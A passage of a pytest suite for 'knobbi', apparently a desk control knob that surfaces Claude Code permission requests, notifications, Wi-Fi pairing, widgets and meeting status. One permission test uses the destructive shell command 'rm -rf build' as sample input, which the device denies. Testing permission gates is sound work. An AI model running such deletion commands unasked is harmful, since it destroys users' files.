import asyncio
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

from knobbi import config, control, protocol
from knobbi.hooks import handle_hook, last_assistant_text, tool_detail
from knobbi.hub import Hub
from knobbi.ntfy import cloud_payload, handle_message
from knobbi.transport import AutoLink, FakeLink, NetLink, load_net_key, request_hello

SRC = Path(__file__).resolve().parents[1] / "src"


def make_hub(connected: bool = True) -> tuple[Hub, FakeLink]:
    link = FakeLink(connected=connected)
    return Hub(config.load(None), link), link


def run(coro):
    return asyncio.run(coro)


# ---- protocol ----------------------------------------------------------------

def test_encode_decode_roundtrip():
    msg = {"t": "notify", "title": "Grüße", "body": "ok"}
    line = protocol.encode(msg)
    assert line.endswith(b"\n") and b"\n" not in line[:-1]
    assert protocol.decode(line) == msg


def test_encode_shortens_long_text():
    line = protocol.encode({"t": "notify", "title": "x", "body": "wort " * 2000})
    assert len(line) <= protocol.MAX_LINE
    assert protocol.decode(line)["body"].endswith("…")


@pytest.mark.parametrize("bad", [b"", b"nope", b"[1]", b'{"x":1}'])
def test_decode_rejects(bad):
    with pytest.raises(protocol.ProtocolError):
        protocol.decode(bad)


@pytest.mark.parametrize("spec,ok", [("cmd+shift+a", True), ("esc", True), ("ctrl+c", True), ("f12", True),
                                     ("cmd+cmd+a", False), ("hyper+a", False), ("cmd+", False), ("", False)])
def test_valid_keys(spec, ok):
    assert protocol.valid_keys(spec) is ok


def test_device_action_validates():
    assert protocol.device_action({"id": "m", "label": "Stumm", "kind": "keys", "keys": "CMD+Shift+A"})["keys"] == "cmd+shift+a"
    with pytest.raises(protocol.ProtocolError):
        protocol.device_action({"id": "x", "label": "x", "kind": "media", "media": "louder"})
    with pytest.raises(protocol.ProtocolError):
        protocol.device_action({"id": "x", "label": "x", "kind": "run"})


# ---- config ------------------------------------------------------------------

def test_default_profiles_are_valid_and_matched():
    cfg = config.load(None)
    assert cfg.profile_for("iTerm2").name == "Terminal"
    assert cfg.profile_for("zoom.us").name == "Zoom"
    assert cfg.profile_for("Finder").name == "Mac"
    for p in cfg.profiles:
        assert len(p.device_actions()) <= protocol.MAX_ACTIONS


def test_config_file_overrides_profile(tmp_path):
    path = tmp_path / "config.toml"
    path.write_text('[claude]\nask_timeout = 20\n[[profiles]]\nname = "Terminal"\napps = ["Terminal"]\n'
                    'actions = [{ id = "t", label = "Tests", kind = "run", run = "true" }]\n')
    cfg = config.load(path)
    assert cfg.ask_timeout == 20
    assert [a["id"] for a in cfg.profile_for("Terminal").actions] == ["t"]


# ---- hooks -------------------------------------------------------------------

BASE = {"session_id": "s1", "cwd": "/Users/me/code/knobbi", "transcript_path": "/nonexistent"}


def test_session_lifecycle():
    async def go():
        hub, link = make_hub()
        await handle_hook(hub, {**BASE, "hook_event_name": "SessionStart", "source": "startup"})
        assert link.sent[-1]["state"] == "idle"
        assert link.sent[-1]["name"] == "knobbi"
        await handle_hook(hub, {**BASE, "hook_event_name": "UserPromptSubmit", "prompt": "Bau den Treiber"})
        assert hub.sessions["s1"].state == "working"
        await handle_hook(hub, {**BASE, "hook_event_name": "Stop", "last_assistant_message": "Treiber ist fertig."})
        notify = await link.wait_for("notify")
        assert notify["color"] == "orange" and notify["haptic"] == 10 and "Treiber" in notify["body"]
        await handle_hook(hub, {**BASE, "hook_event_name": "SessionEnd", "reason": "other"})
        assert "s1" not in hub.sessions and link.sent[-1] == {"t": "session", "id": "s1", "state": "ended"}
    run(go())


def test_permission_request_allowed_at_knob():
    async def go():
        hub, link = make_hub()
        task = asyncio.create_task(handle_hook(hub, {**BASE, "hook_event_name": "PermissionRequest", "tool_name": "Bash",
                                                     "tool_input": {"command": "npm test"}}, ask_timeout=5))
        ask = await link.wait_for("ask")
        assert ask["detail"] == "npm test" and ask["tool"] == "Bash"
        await link.inject({"t": "decision", "id": ask["id"], "allow": True})
        out = await task
        assert out == {"hookSpecificOutput": {"hookEventName": "PermissionRequest", "decision": {"behavior": "allow"}}}
        assert hub.sessions["s1"].state == "working"
    run(go())


def test_permission_request_denied_at_knob():
    async def go():
        hub, link = make_hub()
        task = asyncio.create_task(handle_hook(hub, {**BASE, "hook_event_name": "PermissionRequest", "tool_name": "Bash",
                                                     "tool_input": {"command": "rm -rf build"}}, ask_timeout=5))
        ask = await link.wait_for("ask")
        await link.inject({"t": "decision", "id": ask["id"], "allow": False})
        decision = (await task)["hookSpecificOutput"]["decision"]
        assert decision["behavior"] == "deny" and decision["message"]
    run(go())


def test_permission_request_times_out_to_terminal():
    async def go():
        hub, link = make_hub()
        out = await handle_hook(hub, {**BASE, "hook_event_name": "PermissionRequest", "tool_name": "Edit",
                                      "tool_input": {"file_path": "a.py"}}, ask_timeout=0.05)
        assert out is None
        assert link.sent[-1]["t"] == "ask_cancel"
        assert hub.sessions["s1"].state == "waiting"
    run(go())


def test_permission_request_without_board_returns_immediately():
    async def go():
        hub, link = make_hub(connected=False)
        out = await asyncio.wait_for(handle_hook(hub, {**BASE, "hook_event_name": "PermissionRequest",
                                                       "tool_name": "Bash", "tool_input": {"command": "ls"}}), 1)
        assert out is None and link.sent == []
    run(go())


def test_cloud_permission_request_only_notifies():
    async def go():
        hub, link = make_hub()
        out = await handle_hook(hub, {**BASE, "hook_event_name": "PermissionRequest", "tool_name": "Bash",
                                      "tool_input": {"command": "ls"}}, where="cloud")
        assert out is None
        assert not any(m["t"] == "ask" for m in link.sent)
        assert (await link.wait_for("notify"))["color"] == "blue"
    run(go())


def test_idle_prompt_is_ignored():
    async def go():
        hub, link = make_hub()
        await handle_hook(hub, {**BASE, "hook_event_name": "Notification", "notification_type": "idle_prompt",
                                "message": "Claude is waiting for your input"})
        assert link.sent == []
    run(go())


def test_tool_detail_and_transcript(tmp_path):
    assert tool_detail("Bash", {"command": "make", "description": "build"}) == "make"
    assert tool_detail("Edit", {"file_path": "src/a.c"}) == "src/a.c"
    transcript = tmp_path / "t.jsonl"
    transcript.write_text("\n".join(json.dumps(e) for e in [
        {"type": "user", "message": {"content": "hi"}},
        {"type": "assistant", "message": {"content": [{"type": "text", "text": "Alles erledigt."}]}},
        {"type": "assistant", "message": {"content": [{"type": "tool_use", "name": "Bash"}]}},
    ]))
    assert last_assistant_text({"transcript_path": str(transcript)}) == "Alles erledigt."


# ---- ntfy --------------------------------------------------------------------

def test_cloud_payload_roundtrip_through_ntfy():
    async def go():
        hub, link = make_hub()
        data = {"knobbi": 1, "event": "Stop", "session": "c1", "name": "docs-site", "text": "PR erstellt."}
        await handle_message(hub, {"event": "message", "tags": ["knobbi", "Stop"], "message": json.dumps(data)}, "t")
        assert hub.sessions["c1"].where == "cloud" and hub.sessions["c1"].state == "done"
        notify = await link.wait_for("notify")
        assert notify["cap"] == "Claude Code · Cloud" and notify["title"] == "docs-site ist fertig"
    run(go())


def test_plain_ntfy_message_becomes_card():
    async def go():
        hub, link = make_hub()
        await handle_message(hub, {"event": "message", "title": "Backup", "message": "fehlgeschlagen", "priority": 5}, "home")
        notify = await link.wait_for("notify")
        assert notify["color"] == "red" and notify["cap"] == "ntfy · home"
    run(go())


def test_ntfy_is_skipped_when_the_board_subscribes_itself():
    async def go():
        hub, link = make_hub()
        await link.inject({"t": "hello", "v": 1, "fw": "0.1.0", "ntfy": True})
        link.sent.clear()
        await handle_message(hub, {"event": "message", "title": "Backup", "message": "ok"}, "home")
        assert link.sent == []
    run(go())


def test_cloud_payload_rejects_foreign_json():
    assert cloud_payload({"event": "Stop"}) is None
    assert cloud_payload({"knobbi": 1, "event": "Stop", "session": "x"})["session_id"] == "x"


# ---- board messages ----------------------------------------------------------

def test_hello_triggers_resync_with_context():
    async def go():
        hub, link = make_hub()
        await hub.set_app("Ghostty")
        await hub.set_session("s9", name="api", state="working")
        link.sent.clear()
        await link.inject({"t": "hello", "v": 1, "fw": "0.1.0"})
        types = [m["t"] for m in link.sent]
        assert types[0] == "sync" and "session" in types and "timeline" in types and types[-1] == "context"
        assert link.sent[-1]["app"] == "Terminal"
    run(go())


def test_run_action_is_dispatched():
    async def go():
        hub, link = make_hub()
        cfg = config.Config(profiles=[config.Profile("Dev", ["Terminal"], [
            {"id": "t", "label": "Tests", "kind": "run", "run": "echo ok"}])])
        hub.config = cfg
        seen = asyncio.Event()

        async def on_action(profile, action):
            assert action["run"] == "echo ok"
            seen.set()

        hub.on_action = on_action
        await hub.set_app("Terminal")
        await link.inject({"t": "action", "app": "Dev", "id": "t", "kind": "run"})
        await asyncio.wait_for(seen.wait(), 1)
    run(go())


# ---- control socket + knobctl end to end ---------------------------------------

def test_knobctl_hook_end_to_end(tmp_path):
    sock = tmp_path / "k.sock"

    async def go():
        hub, link = make_hub()
        server = await control.serve(hub, sock)
        env = {**os.environ, "KNOBBI_SOCKET": str(sock), "PYTHONPATH": str(SRC)}
        payload = json.dumps({**BASE, "hook_event_name": "PermissionRequest", "tool_name": "Bash",
                              "tool_input": {"command": "git push"}})
        proc = await asyncio.create_subprocess_exec(sys.executable, "-m", "knobbi.cli", "hook", "--timeout", "5",
                                                    stdin=asyncio.subprocess.PIPE, stdout=asyncio.subprocess.PIPE, env=env)
        proc.stdin.write(payload.encode())
        proc.stdin.close()
        ask = await link.wait_for("ask", timeout=10)
        await link.inject({"t": "decision", "id": ask["id"], "allow": True})
        out = await asyncio.wait_for(proc.stdout.read(), 10)
        assert await proc.wait() == 0
        server.close()
        return json.loads(out)

    out = asyncio.run(go())
    assert out["hookSpecificOutput"]["decision"]["behavior"] == "allow"


def test_knobctl_hook_is_silent_without_knobd(tmp_path):
    env = {**os.environ, "KNOBBI_SOCKET": str(tmp_path / "missing.sock"), "PYTHONPATH": str(SRC)}
    res = subprocess.run([sys.executable, "-m", "knobbi.cli", "hook"], input='{"hook_event_name":"Stop"}',
                         capture_output=True, text=True, env=env, timeout=10)
    assert res.returncode == 0 and res.stdout == ""


def test_cloud_hook_script_needs_remote_and_topic(tmp_path):
    script = Path(__file__).resolve().parents[2] / "plugins" / "knobbi-cloud" / "hooks" / "knobbi-cloud-hook.py"
    env = {k: v for k, v in os.environ.items() if not k.startswith(("KNOBBI_", "CLAUDE_CODE_REMOTE"))}
    res = subprocess.run([sys.executable, str(script)], input='{"hook_event_name":"Stop"}',
                         capture_output=True, text=True, env=env, timeout=10)
    assert res.returncode == 0 and res.stdout == ""


# ---- Wi-Fi link --------------------------------------------------------------

class FakeBoardServer:
    """Speaks the board's side of the TCP link: auth first, then hello."""

    def __init__(self, code: str) -> None:
        self.code = code
        self.received: list[dict] = []
        self.got = asyncio.Event()

    async def handle(self, reader, writer):
        auth = json.loads(await reader.readline())
        if auth != {"t": "auth", "token": self.code}:
            writer.write(b'{"t":"auth_failed"}\n')
            await writer.drain()
            writer.close()
            return
        writer.write(b'{"t":"hello","v":1,"fw":"0.1.0","ntfy":false}\n')
        writer.write(b'{"t":"decision","id":"a1","allow":true}\n')
        await writer.drain()
        while line := await reader.readline():
            self.received.append(json.loads(line))
            self.got.set()


def test_netlink_pairs_and_relays():
    async def go():
        board = FakeBoardServer("1234-5678")
        server = await asyncio.start_server(board.handle, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        link = NetLink("127.0.0.1", "1234-5678", port=port)
        hub = Hub(config.load(None), link)
        task = asyncio.create_task(link.run())
        for _ in range(100):
            if hub.board:
                break
            await asyncio.sleep(0.02)
        assert hub.board["fw"] == "0.1.0" and hub.connected
        await asyncio.wait_for(board.got.wait(), 2)
        assert board.received[0]["t"] == "sync"
        task.cancel()
        server.close()
    run(go())


def test_netlink_wrong_code_is_rejected(caplog):
    async def go():
        board = FakeBoardServer("1234-5678")
        server = await asyncio.start_server(board.handle, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        link = NetLink("127.0.0.1", "0000-0000", port=port)
        task = asyncio.create_task(link.run())
        await asyncio.sleep(0.3)
        assert not link.connected
        task.cancel()
        server.close()
    with caplog.at_level("ERROR"):
        run(go())
    assert "rejected the pairing code" in caplog.text


def test_autolink_learns_wifi_over_usb_and_falls_back(tmp_path):
    async def go():
        board = FakeBoardServer("1234-5678")
        server = await asyncio.start_server(board.handle, "127.0.0.1", 0)
        port = server.sockets[0].getsockname()[1]
        usb = FakeLink(connected=False)
        key_file = tmp_path / "board.json"
        link = AutoLink(usb, key_file, net_factory=lambda host, code: NetLink(host, code, port=port))
        hub = Hub(config.load(None), link)
        task = asyncio.create_task(link.run())
        await asyncio.sleep(0.05)
        assert not link.connected and link.net is None  # no cable, nothing learned yet

        usb.connected = True  # cable in: the board tells its Wi-Fi address and code
        await usb.on_connect()
        assert (await usb.wait_for("net_key"))["t"] == "net_key"
        await usb.inject({"t": "net_key", "host": "knobbi.local", "ip": "127.0.0.1", "code": "1234-5678"})
        assert load_net_key(key_file)["code"] == "1234-5678"
        assert key_file.stat().st_mode & 0o077 == 0
        assert link.connected and not link.over_wifi and link.net is None

        usb.connected = False  # cable out: over the Wi-Fi
        await usb.on_disconnect()
        for _ in range(100):
            if link.net and link.net.connected and hub.board.get("fw") == "0.1.0":
                break
            await asyncio.sleep(0.02)
        assert link.over_wifi and hub.connected
        await asyncio.wait_for(board.got.wait(), 2)
        assert board.received[0]["t"] == "sync"

        usb.connected = True  # cable back: the Wi-Fi link goes
        await usb.on_connect()
        assert link.net is None and not link.over_wifi
        assert await link.send({"t": "ping"}) and usb.sent[-1]["t"] in ("ping", "net_key")
        task.cancel()
        server.close()
    run(go())


def test_sessions_survive_a_restart(tmp_path):
    path = tmp_path / "sessions.json"
    async def go():
        hub, _ = make_hub()
        hub.load_sessions(path)  # nothing there yet
        await hub.set_session("a", name="knobbi", state="working", text="baut")
        await hub.set_session("b", name="zwift", state="waiting")
        await hub.set_session("c", name="weg", state="done")
        await hub.set_session("c", state="ended")
        assert path.stat().st_mode & 0o077 == 0
        old = json.loads(path.read_text())
        old.append({"id": "z", "name": "alt", "state": "done", "since": 1, "text": ""})  # long ago
        path.write_text(json.dumps(old))

        again, link = make_hub()
        again.load_sessions(path)
        assert set(again.sessions) == {"a", "b"}
        assert again.sessions["a"].text == "baut" and again.sessions["a"].state == "working"
        assert again.sessions["b"].state == "working"  # its question did not survive
        await again.resync()
        assert {m["id"] for m in link.sent if m["t"] == "session"} == {"a", "b"}
    run(go())


def test_config_device_host(tmp_path):
    path = tmp_path / "config.toml"
    path.write_text('[device]\nhost = "knobbi.local"\npair_code = "1234-5678"\n')
    cfg = config.load(path)
    assert cfg.host == "knobbi.local" and cfg.pair_code == "1234-5678"


# ---- widgets -----------------------------------------------------------------

WIDGETS = Path(__file__).resolve().parents[2] / "widgets"


def test_widget_install_round_trip():
    async def go():
        hub, link = make_hub()
        spec = json.loads((WIDGETS / "wetter.json").read_text())
        call = asyncio.create_task(control.dispatch(hub, {"op": "widget_add", "spec": spec}))
        sent = await link.wait_for("widget_install")
        assert sent["spec"]["id"] == "wetter" and sent["ref"]
        await link.inject({"t": "widget_result", "ref": sent["ref"], "id": "wetter", "ok": True})
        assert (await call)["ok"] is True
    run(go())


def test_widget_call_times_out_and_reports_errors():
    async def go():
        hub, link = make_hub()
        reply = await hub.widget_call({"t": "widget_list"}, timeout=0.05)
        assert reply["ok"] is False and "nicht geantwortet" in reply["error"]
        call = asyncio.create_task(hub.widget_call({"t": "widget_remove", "id": "x"}))
        sent = await link.wait_for("widget_remove")
        await link.inject({"t": "widget_result", "ref": sent["ref"], "ok": False, "error": "Kein Widget"})
        assert (await call) == {"t": "widget_result", "ref": sent["ref"], "ok": False, "error": "Kein Widget"}
    run(go())
    hub, _ = make_hub(connected=False)
    assert run(hub.widget_call({"t": "widget_list"}))["ok"] is False


def test_knobctl_widget_set_values(tmp_path):
    from knobbi.cli import load_widget
    spec = load_widget(str(WIDGETS / "wetter.json"), ["ort=München", "lat=48.14"])
    assert spec["values"] == {"ort": "München", "lat": "48.14"}
    with pytest.raises(ValueError, match="unbekannte Einstellung"):
        load_widget(str(WIDGETS / "wetter.json"), ["stadt=X"])
    bad = tmp_path / "bad.json"
    bad.write_text('{"id": "x"}')
    with pytest.raises(ValueError, match="kein Knobbi-Widget"):
        load_widget(str(bad), [])


def test_widget_messages_have_a_size_limit():
    assert len(protocol.encode({"t": "widget_install", "spec": {"x": "y" * 3000}})) > protocol.MAX_LINE
    with pytest.raises(protocol.ProtocolError):
        protocol.encode({"t": "widget_install", "spec": {"x": "y" * 9000}})


def test_nowplaying_parse():
    from knobbi import nowplaying
    sep = nowplaying.SEP
    line = sep.join(["Spotify", "playing", "Song", "Band", "Album", "61", "200",
                     "https://i.scdn.co/image/ab67616d0000b273abc"]) + "\n"
    d = nowplaying.parse(line, 1796800000.0)
    assert d["playing"] and d["state"] == "spielt" and d["track"] == "Song" and d["artist"] == "Band"
    assert d["artwork"].startswith("https://i.scdn.co/") and d["progress"] == 0.305
    off = nowplaying.parse("", 1796800000.0)
    assert off["playing"] is False and off["state"] == "aus" and off["artwork"] == ""
    paused = nowplaying.parse(line.replace("playing", "paused").replace("https://", "file://"), 0)
    assert paused["state"] == "Pause" and paused["artwork"] == ""


def test_request_hello_makes_a_rising_dtr_edge():
    class Port:
        def __init__(self):
            self.changes = []

        @property
        def dtr(self):
            return self.changes[-1] if self.changes else True

        @dtr.setter
        def dtr(self, value):
            self.changes.append(value)

    port = Port()
    request_hello(port, pause_s=0)
    assert port.changes == [False, True]


# ---- Wi-Fi over USB --------------------------------------------------------------

def test_set_wifi_waits_until_online():
    async def go():
        hub, link = make_hub()
        call = asyncio.create_task(control.dispatch(hub, {"op": "wifi", "ssid": "Heim", "pass": "geheim123", "timeout": 2}))
        sent = await link.wait_for("wifi")
        assert sent == {"t": "wifi", "ssid": "Heim", "pass": "geheim123"}
        await link.inject({"t": "wifi_status", "state": "connecting", "ssid": "Heim", "ip": "", "reason": 0})
        await link.inject({"t": "wifi_status", "state": "online", "ssid": "Heim", "ip": "192.168.1.7", "reason": 0})
        reply = await call
        assert reply["ok"] is True and reply["wifi"]["ip"] == "192.168.1.7"
        assert hub.snapshot()["wifi"]["state"] == "online"
    run(go())


def test_set_wifi_explains_a_wrong_password():
    async def go():
        hub, link = make_hub()
        call = asyncio.create_task(hub.set_wifi("Heim", "falsch123", timeout=0.3))
        await link.wait_for("wifi")
        await link.inject({"t": "wifi_status", "state": "connecting", "ssid": "Heim", "ip": "", "reason": 15})
        reply = await call
        assert reply["ok"] is False and "Passwort falsch" in reply["error"]
    run(go())


def test_wifi_and_bootloader_refused_over_wifi_link():
    async def go():
        hub, link = make_hub()
        link.over_wifi = True
        assert (await hub.set_wifi("Heim", "geheim123"))["ok"] is False
        assert (await control.dispatch(hub, {"op": "bootloader"}))["ok"] is False
        assert not [m for m in link.sent if m["t"] in ("wifi", "bootloader")]
    run(go())


def test_knobctl_wifi_never_takes_the_password_as_argument():
    from knobbi import cli
    with pytest.raises(SystemExit):
        cli.main(["wifi", "Heim", "geheim123"])


def test_knobctl_ota_rejects_a_file_that_is_no_firmware(tmp_path, capsys):
    from knobbi import cli
    bad = tmp_path / "x.bin"
    bad.write_bytes(b"hello")
    assert cli.main(["ota", str(bad), "--host", "127.0.0.1:9", "--code", "1"]) == 1
    assert "kein ESP-App-Image" in capsys.readouterr().err


def test_knobctl_ota_posts_image_with_code(tmp_path):
    import http.server
    import threading
    from knobbi import cli
    got = {}

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            got["code"] = self.headers["X-Knobbi-Code"]
            got["body"] = self.rfile.read(int(self.headers["Content-Length"]))
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"OK\n")

        def log_message(self, *a):
            pass

    srv = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.handle_request, daemon=True).start()
    image = tmp_path / "knobbi.bin"
    image.write_bytes(b"\xe9" + b"\0" * 100)
    host = f"127.0.0.1:{srv.server_port}"
    assert cli.main(["ota", str(image), "--host", host, "--code", "1234-5678"]) == 0
    assert got == {"code": "1234-5678", "body": image.read_bytes()}


def test_knobctl_wifi_keychain_sends_the_stored_password(monkeypatch):
    from knobbi import cli
    sent = {}
    monkeypatch.setattr(cli, "keychain_password", lambda ssid: "geheim123" if ssid == "Heim" else None)
    monkeypatch.setattr(cli, "current_ssid", lambda: "Heim")
    monkeypatch.setattr(cli, "request", lambda req, timeout=5.0: sent.update(req) or
                        {"ok": True, "wifi": {"state": "online", "ssid": "Heim", "ip": "10.0.0.2"}})
    assert cli.main(["wifi", "--keychain"]) == 0
    assert sent["ssid"] == "Heim" and sent["pass"] == "geheim123"


def test_nowplaying_reads_spotify_web_player_titles():
    from knobbi import nowplaying
    on = nowplaying.parse_web_title("Blinding Lights • The Weeknd", "Brave Browser", 0)
    assert on["playing"] and on["track"] == "Blinding Lights" and on["artist"] == "The Weeknd"
    assert on["app"] == "Spotify im Brave Browser"
    off = nowplaying.parse_web_title("Spotify – Web Player", "Brave Browser", 0)
    assert not off["playing"] and off["state"] == "Pause" and off["track"] == ""


def test_nowplaying_time_and_progress():
    from knobbi import nowplaying
    d = nowplaying.with_time({"position": 83, "duration": 225})
    assert d["time"] == "1:23 / 3:45" and d["progress"] == 0.369
    assert nowplaying.with_time({"position": 0, "duration": 0})["time"] == ""


def test_nowplaying_web_clock_holds_while_paused():
    from knobbi.nowplaying import Clock
    c = Clock()
    assert c.position("a|x", True, 100.0) == 0
    assert c.position("a|x", True, 130.0) == 30
    assert c.position("a|x", False, 140.0) == 40
    assert c.position("a|x", False, 500.0) == 40
    assert c.position("a|x", True, 510.0) == 40
    assert c.position("b|y", True, 520.0) == 0  # next track starts at zero


def test_energy_config_goes_to_the_board():
    async def go():
        hub, link = make_hub()
        r = await control.dispatch(hub, {"op": "energy", "wr1": "10.0.0.5:502", "goe": "10.0.0.7", "unit": 1})
        assert r["ok"]
        assert link.sent[-1] == {"t": "energy_cfg", "wr1": "10.0.0.5:502", "wr2": "", "goe": "10.0.0.7", "unit": 1}
    run(go())


def test_volume_parse():
    from knobbi import volume
    assert volume.parse("19,false") == (19, False)
    assert volume.parse("100,true\n") == (100, True)
    assert volume.parse("missing value,missing value") is None


# ---- Mac load (macstats) -----------------------------------------------------------

VM_STAT = """Mach Virtual Memory Statistics: (page size of 16384 bytes)
Pages free:                                    70780.
Pages active:                                 525810.
Pages wired down:                             200592.
Pages purgeable:                               14475.
"Translation faults":                     1804776965.
File-backed pages:                            393935.
Anonymous pages:                              657858.
Pages stored in compressor:                   519622.
Pages occupied by compressor:                 209656.
"""


def test_macstats_cpu_percent_from_ticks():
    from knobbi import macstats
    assert macstats.cpu_percent((100, 50, 1000, 0), (309, 166, 1671, 0)) == 33
    assert macstats.cpu_percent((1, 1, 1, 0), (1, 1, 1, 0)) is None  # no time passed
    assert macstats.cpu_percent((5, 5, 5, 0), (4, 5, 6, 0)) is None  # counter wrapped


def test_macstats_memory_like_activity_monitor():
    from knobbi import macstats
    vm = macstats.parse_vm_stat(VM_STAT)
    assert vm["page size"] == 16384 and vm["anonymous pages"] == 657858 and vm["translation faults"] == 1804776965
    # (anonymous - purgeable + wired + compressed) * page size, of 24 GiB
    assert macstats.memory_used(vm, 24 * 2**30) == (67, 17.3)
    assert macstats.memory_used({}, 24 * 2**30) is None


def test_macstats_heat_and_widget_data():
    from knobbi import macstats
    assert macstats.parse_battery_temp('    {\n      "Temperature" = 3089\n      "VirtualTemperature" = 3569\n') == 30.9
    assert macstats.parse_battery_temp("") is None  # desktop Mac without battery
    assert macstats.parse_thermal("1\n") == 1 and macstats.parse_thermal("") is None
    calm = macstats.data(12, (40, 9.6), 24 * 2**30, 0, 30.9, 100.0)
    assert calm["temp"] == "Akku 31 °C" and calm["farbe"] == "green" and calm["ram_total_gb"] == 24
    hot = macstats.data(95, (40, 9.6), 24 * 2**30, 2, 30.9, 100.0)
    assert hot["temp"] == "Wärme hoch" and hot["farbe"] == "yellow" and hot["waerme"] == "hoch"
    desktop = macstats.data(None, None, 0, None, None, 100.0)
    assert "cpu" not in desktop and desktop["temp"] == ""


def test_macstats_reads_this_mac():
    from knobbi import macstats
    if sys.platform != "darwin":
        pytest.skip("macOS only")
    first = macstats.cpu_ticks()
    assert first and len(first) == 4
    d, _ = run(macstats.read(first))
    assert 0 <= d["ram"] <= 100 and d["thermal"] in macstats.THERMAL


# ---- meetings --------------------------------------------------------------------------

PS = """    1 /sbin/launchd
  517 Core Audio Driver (MSTeamsAudioDevice.driver)
 1962 /Applications/Brave Browser.app/Contents/MacOS/Brave Browser
 4100 /Applications/zoom.us.app/Contents/MacOS/zoom.us
 4188 /Applications/zoom.us.app/Contents/Frameworks/CptHost.app/Contents/MacOS/CptHost
 5200 /Applications/Microsoft Teams.app/Contents/MacOS/MSTeams
 5230 /Applications/Microsoft Teams.app/Contents/Helpers/Microsoft Teams WebView Helper
"""


def test_meeting_parses_processes_and_microphone_users():
    from knobbi import meeting
    procs = meeting.parse_ps(PS)
    assert procs[1962] == "/Applications/Brave Browser.app/Contents/MacOS/Brave Browser"
    assert {"CptHost", "MSTeams", "Brave Browser"} <= meeting.names(procs)
    # bundle id or app folder of the recording process; Siri listening is no meeting
    assert meeting.mic_users([(768, "com.apple.CoreSpeech"), (5300, "com.microsoft.teams2")], procs) == {"Teams"}
    assert meeting.mic_users([(5230, "")], procs) == {"Teams"}
    assert meeting.mic_users([(4100, "us.zoom.xos")], procs) == {"Zoom"}
    assert meeting.mic_users([], procs) == set()


def test_meeting_detects_meet_calls_not_the_start_page():
    from knobbi import meeting
    assert meeting.meet_open("https://meet.google.com/abc-defg-hij?authuser=0\n")
    assert meeting.meet_open("https://www.google.com/\nhttps://meet.google.com/xyz-abcd-efg\n")
    assert not meeting.meet_open("https://meet.google.com/landing\nhttps://meet.google.com/\n")
    assert not meeting.meet_open("https://meet.google.com/abc-defg-hijk\n")


def test_meeting_detect_order_and_debounce():
    from knobbi import meeting
    assert meeting.detect({"CptHost"}, set(), False) == "Zoom"
    assert meeting.detect({"MSTeams"}, {"Teams"}, True) == "Teams"
    assert meeting.detect({"MSTeams"}, set(), False) == ""  # Teams open, but no call
    assert meeting.detect(set(), set(), True) == "Google Meet"
    d = meeting.Debounce(misses=2)
    assert [d.update(x) for x in ["Zoom", "", "Zoom", "", "", ""]] == ["Zoom", "Zoom", "Zoom", "Zoom", "", ""]
    assert d.update("Teams") == "Teams"


def test_meeting_profile_overrides_front_app():
    from knobbi import meeting
    for name in meeting.NAMES:
        assert config.load(None).meeting_profile(name) is not None

    async def go():
        hub, link = make_hub()
        await hub.set_app("Ghostty")
        assert link.sent[-1]["app"] == "Terminal"
        await meeting.announce(hub, "Teams")
        assert {"t": "status", "key": "meeting", "label": "Meeting läuft", "color": "red"} in link.sent
        card = next(m for m in link.sent if m["t"] == "notify")
        assert card["title"] == "Meeting läuft" and card["body"] == "Microsoft Teams"
        ctx = link.sent[-1]
        assert ctx["t"] == "context" and ctx["app"] == "Teams"
        assert [a["keys"] for a in ctx["actions"]] == ["cmd+shift+m", "cmd+shift+o", "cmd+shift+k", "cmd+shift+h"]
        link.sent.clear()
        await hub.set_app("Finder")  # another app in front: the meeting deck stays
        assert hub.profile.name == "Teams" and not link.sent
        await meeting.announce(hub, "")
        assert link.sent[0] == {"t": "status", "key": "meeting", "label": "", "color": ""}
        assert link.sent[-1]["app"] == "Mac" and hub.snapshot()["meeting"] == ""
        await meeting.announce(hub, "Google Meet")
        assert [a["keys"] for a in link.sent[-1]["actions"]][:3] == ["cmd+d", "cmd+e", "ctrl+cmd+h"]
    run(go())


def test_input_and_screenshot_token():
    async def go():
        hub, link = make_hub()
        r = await control.dispatch(hub, {"op": "input", "what": "tap", "x": 40, "y": 300})
        assert r["ok"] and link.sent[-1] == {"t": "input", "what": "tap", "n": 1, "x": 40, "y": 300}
        hub.wifi = {"state": "online", "ip": "10.0.0.9"}
        call = asyncio.create_task(control.dispatch(hub, {"op": "shot_token"}))
        await link.wait_for("shot_token")
        await link.inject({"t": "shot_token", "token": "abc123"})
        assert (await call) == {"ok": True, "token": "abc123", "ip": "10.0.0.9"}
    run(go())


def test_settings_reach_the_board():
    async def go():
        hub, link = make_hub()
        r = await control.dispatch(hub, {"op": "settings", "standby_min": 5})
        assert r["ok"] and link.sent[-1] == {"t": "settings", "standby_min": 5}
    run(go())


# ---- deck: kinds, layout, states, editor ---------------------------------------------------

def test_deck_device_actions_carry_icon_color_and_dial():
    from knobbi import keyboard
    cfg = config.load(None)
    mac = cfg.profile_for("Finder")
    acts = {a["id"]: a for a in mac.device_actions()}
    assert acts["play"]["icon"] == "play" and acts["play"]["color"] == "green"
    assert acts["volume"] == {"id": "volume", "label": "Lautstärke", "kind": "dial", "icon": "volume",
                              "color": "orange", "left": "vol_down", "right": "vol_up"}
    assert acts["mic"]["kind"] == "mic" and "keys" not in acts["mic"]
    assert cfg.profile_for("Claude").name == "Claude" and cfg.profile_for("Brave Browser").name == "Browser"
    zoom = {a["id"]: a for a in cfg.profile_for("zoom.us").device_actions(keyboard.mapper("German"))}
    assert zoom["hand"]["keys"] == "alt+z"  # QWERTZ: the key that says Y
    tabs = {a["id"]: a for a in cfg.profile_for("Arc").device_actions(keyboard.mapper("German"))}["tabs"]
    assert tabs["left"] == "cmd+alt+left"
    assert keyboard.mapper("U.S.")("alt+y") == "alt+y" and keyboard.is_qwertz("Swiss German")
    assert not keyboard.is_qwertz("Polish Pro") and not keyboard.is_qwertz("")


def test_deck_action_checks():
    ok = {"id": "a", "label": "A"}
    protocol.check_action(ok | {"kind": "dial", "left": "up", "right": "vol_up"})
    protocol.check_action(ok | {"kind": "multi", "steps": [{"kind": "keys", "keys": "cmd+t"}, {"kind": "delay", "seconds": 0.2},
                                                          {"kind": "open", "open": "https://example.org"}]}, web=True)
    bad = [
        (ok | {"kind": "dial", "left": "up"}, False),
